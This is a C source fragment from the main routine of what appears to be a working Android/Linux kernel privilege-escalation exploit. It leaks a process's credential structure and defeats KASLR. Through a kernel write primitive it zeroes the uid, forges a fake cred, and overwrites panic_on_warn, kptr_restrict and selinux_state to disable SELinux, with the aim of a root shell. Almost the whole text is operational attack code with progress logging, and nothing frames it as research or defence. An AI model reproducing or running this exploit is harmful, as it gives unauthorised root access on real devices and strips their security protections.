        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    if (g_fake_stage && write_ksu_script() != 0)
    {
        logf("[-] cannot write /data/local/tmp/ksu_stage.sh\n");
        return 1;
    }

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + CRED_UID_OFF);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (ensure_pool() != 0)
        return 1;
    ensure_raw();

    if (g_capload)
        return run_capload_chain(release, R, C, go_fd, st_fd, raw);

    if (g_seoff_stage)
    {
        /* First write targets the leaked cred uid (already a real address)
         * just to let run_plant discover the KASLR slide. */
        logf("[+] seoff: probe write to discover KASLR slide...\n");
        if (stage_write(R + CRED_UID_OFF, 0, "slide_probe", raw, NULL))
        {
            logf("[-] slide probe failed\n");
            close(go_fd); close(st_fd);
            kill(C, SIGKILL); waitpid(C, NULL, 0);
            return 1;
        }
        if (!g_slide)
        {
            logf("[-] KASLR slide not discovered\n");
            close(go_fd); close(st_fd);
            kill(C, SIGKILL); waitpid(C, NULL, 0);
            return 1;
        }
        if (discover_phys_kernel_base(raw))
        {
            logf("[-] cannot determine phys_kernel_base\n");
            close(go_fd); close(st_fd);
            kill(C, SIGKILL); waitpid(C, NULL, 0);
            return 1;
        }
        {
            unsigned long long pow_lm = kimg_to_lm(PANIC_ON_WARN_STATIC);
            logf("[+] seoff: zeroing panic_on_warn via linear map %#llx\n", pow_lm);
            if (stage_write(pow_lm, 0, "panic_on_warn", raw, NULL))
            {
                logf("[-] panic_on_warn write failed\n");
                close(go_fd); close(st_fd);
                kill(C, SIGKILL); waitpid(C, NULL, 0);
                return 1;
            }
        }
        {
            unsigned long long se_lm = kimg_to_lm(SELINUX_STATE_STATIC);
            logf("[+] seoff: selinux_lm=%#llx\n", se_lm);
            if (stage_write(se_lm - 7, 0, "selinux", raw, NULL))
            {
                logf("[-] selinux write failed\n");
                close(go_fd); close(st_fd);
                kill(C, SIGKILL); waitpid(C, NULL, 0);
                return 1;
            }
        }
        logf("[+] seoff: SELinux disabled\n");
        close(go_fd); close(st_fd);
        kill(C, SIGKILL); waitpid(C, NULL, 0);
        return 0;
    }

    if (!g_fake_stage)
    {
        struct plant_res r;
        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] plant attempt %d/3\n", a + 1);
            run_plant(R + CRED_UID_OFF, 1, 0, &r, raw);
        }
        if (!r.ok)
            park_forever("no successful plant");
        if (g_double_test)
        {
            logf("[+] double: first write OK slide=%#llx\n", g_slide);
            if (discover_phys_kernel_base(raw))
                park_forever("cannot determine phys_kernel_base");
            unsigned long long pow_lm = kimg_to_lm(PANIC_ON_WARN_STATIC);
            logf("[+] double: panic_on_warn via linear map %#llx\n", pow_lm);
            if (stage_write(pow_lm, 0, "double_pow", raw, NULL))
                logf("[!] double: panic_on_warn write failed\n");
            else
                logf("[+] double: panic_on_warn write OK\n");
            logf("[+] double: test complete\n");
            close(go_fd); close(st_fd);
            kill(C, SIGKILL); waitpid(C, NULL, 0);
            return 0;
        }
        if (g_extract_diag || g_extract)
        {
            logf("[+] extract: uid zeroed, slide=%#llx, doing additional writes\n",
                 g_slide);
            if (!g_slide)
                park_forever("extract: no KASLR slide");
            if (discover_phys_kernel_base(raw))
                park_forever("extract: cannot determine phys_kernel_base");

            unsigned long long pow_lm = kimg_to_lm(PANIC_ON_WARN_STATIC);
            logf("[+] extract: zeroing panic_on_warn LM=%#llx\n", pow_lm);
            if (stage_write(pow_lm, 0, "pow", raw, NULL))
                logf("[!] extract: panic_on_warn write failed\n");

            unsigned long long kptr_lm = kimg_to_lm(KPTR_RESTRICT_STATIC);
            logf("[+] extract: zeroing kptr_restrict LM=%#llx\n", kptr_lm);
            if (stage_write(kptr_lm, 0, "kptr", raw, NULL))
                logf("[!] extract: kptr_restrict write failed\n");

            unsigned long long se_lm = kimg_to_lm(SELINUX_STATE_STATIC);
            logf("[+] extract: zeroing selinux_state LM=%#llx\n", se_lm);
            if (stage_write(se_lm, 0, "se_lm", raw, NULL))
                logf("[!] extract: selinux_state LM write failed\n");

            {
                char enfbuf[16] = {0};
                int enf = open("/sys/fs/selinux/enforce", O_RDONLY);
                if (enf >= 0) { read(enf, enfbuf, sizeof(enfbuf)-1); close(enf); }
                logf("[+] extract: enforce after LM write = [%s]\n", enfbuf);
            }

            unsigned long long se_img = SELINUX_STATE_STATIC + g_slide;
            logf("[+] extract: zeroing selinux_state IMAGE_VA=%#llx\n", se_img);
            if (stage_write(se_img, 0, "se_imgva", raw, NULL))
                logf("[!] extract: selinux_state IMGVA write failed\n");

            {
                char enfbuf[16] = {0};
                int enf = open("/sys/fs/selinux/enforce", O_RDONLY);
                if (enf >= 0) { read(enf, enfbuf, sizeof(enfbuf)-1); close(enf); }
                logf("[+] extract: enforce after IMGVA write = [%s]\n", enfbuf);
            }

            logf("[+] extract: all writes done, waking child\n");
        }
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));

        /* The self-parent payload used for fake cred is RB_EMPTY_NODE(),
         * which triggers timerqueue_del()'s WARN before rb_erase().  The
         * initial zero-write payload has parent=0 and avoids that WARN.
         * Retarget it to panic_on_warn after base calibration, before the
         * self-parent write.  kimg_to_lm uses the calibrated base. */
        if (read_panic_on_warn() != 0) {
            g_retarget_pow = 1;
            logf("[+] panic_on_warn!=0, zeroing via retarget-after-plant1\n");
            if (stage_write(R + CRED_UID_OFF, 0, "panic_on_warn_first", raw, NULL))
                park_forever("panic_on_warn first write failed");
            g_retarget_pow = 0;
            logf("[+] panic_on_warn zeroed (slide=%#llx), safe for mode-2\n",
                 g_slide);
            if (g_disarm_only && !g_disarm_selinux)
            {
                logf("[+] disarm mode: panic_on_warn zeroed, verifying...\n");
                int v2 = read_panic_on_warn();
                logf("[+] disarm: panic_on_warn now=%d, exiting\n", v2);
                close(go_fd); close(st_fd);
                kill(C, SIGKILL); waitpid(C, NULL, 0);
                return v2 == 0 ? 0 : 1;
            }
        }

        if (g_disarm_only && !g_disarm_selinux)
        {
            logf("[+] disarm: panic_on_warn was already 0, exiting\n");
            close(go_fd); close(st_fd);
            kill(C, SIGKILL); waitpid(C, NULL, 0);
            return 0;
        }

        if (g_disarm_selinux)
        {
            if (!g_slide)
                park_forever("no KASLR slide for selinux zero");
            if (!g_phys_kernel_base && discover_phys_kernel_base(raw))
                park_forever("cannot determine phys_kernel_base");
            unsigned long long se_lm = kimg_to_lm(SELINUX_STATE_STATIC);
            logf("[+] disarm+selinux: zeroing selinux_state via LM %#llx\n", se_lm);
            if (stage_write(se_lm, 0, "selinux", raw, NULL))
                park_forever("selinux write failed");
            logf("[+] disarm+selinux: selinux_state zeroed, exiting\n");
            close(go_fd); close(st_fd);
            kill(C, SIGKILL); waitpid(C, NULL, 0);
            return 0;
        }

        if (stage_write(g_child_task + OFF_TASK_CRED, 2, "fake_cred",
                        raw, &fc))
            park_forever("fake cred write failed");
        logf("[+] fake cred A=%#llx\n", fc.A);
        if (g_credonly)
        {
            logf("[+] credonly: fake_cred done, exiting without waking child\n");
            close(go_fd); close(st_fd);
            kill(C, SIGKILL); waitpid(C, NULL, 0);
            return 0;
        }
        if (g_noselinux || g_ddimg || g_exitonly == 3 || g_exitonly == 4)
        {
            logf("[+] %s mode: skipping selinux write\n",
                 g_ddimg ? "ddimg" : g_exitonly == 4 ? "load" :
                 g_exitonly == 3 ? "getuid" : "noselinux");
        }
        else
        {
            if (!g_slide)
                park_forever("no KASLR slide");
            if (!g_phys_kernel_base && discover_phys_kernel_base(raw))
                park_forever("cannot determine phys_kernel_base");
            unsigned long long se_lm = kimg_to_lm(SELINUX_STATE_STATIC);
            logf("[+] selinux_lm=%#llx\n", se_lm);
            if (stage_write(se_lm - 7, 0, "selinux", raw, NULL))
                park_forever("selinux write failed");
        }
        /* kptr_restrict write skipped — pre-resolved symbols eliminate
         * the need for /proc/kallsyms, saving one exploit write */
        /* uid/gid in the cred are corrupted by rb_erase, but the child
         * has FULLCAP (caps at off 0x28+ are untouched) and can call
         * setresuid(0,0,0)/setresgid(0,0,0) itself — saves 6 exploit
         * iterations that would risk kernel heap corruption. */
    }
    logf("[+] cred writes landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_fake_stage)
        hold_forever();
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
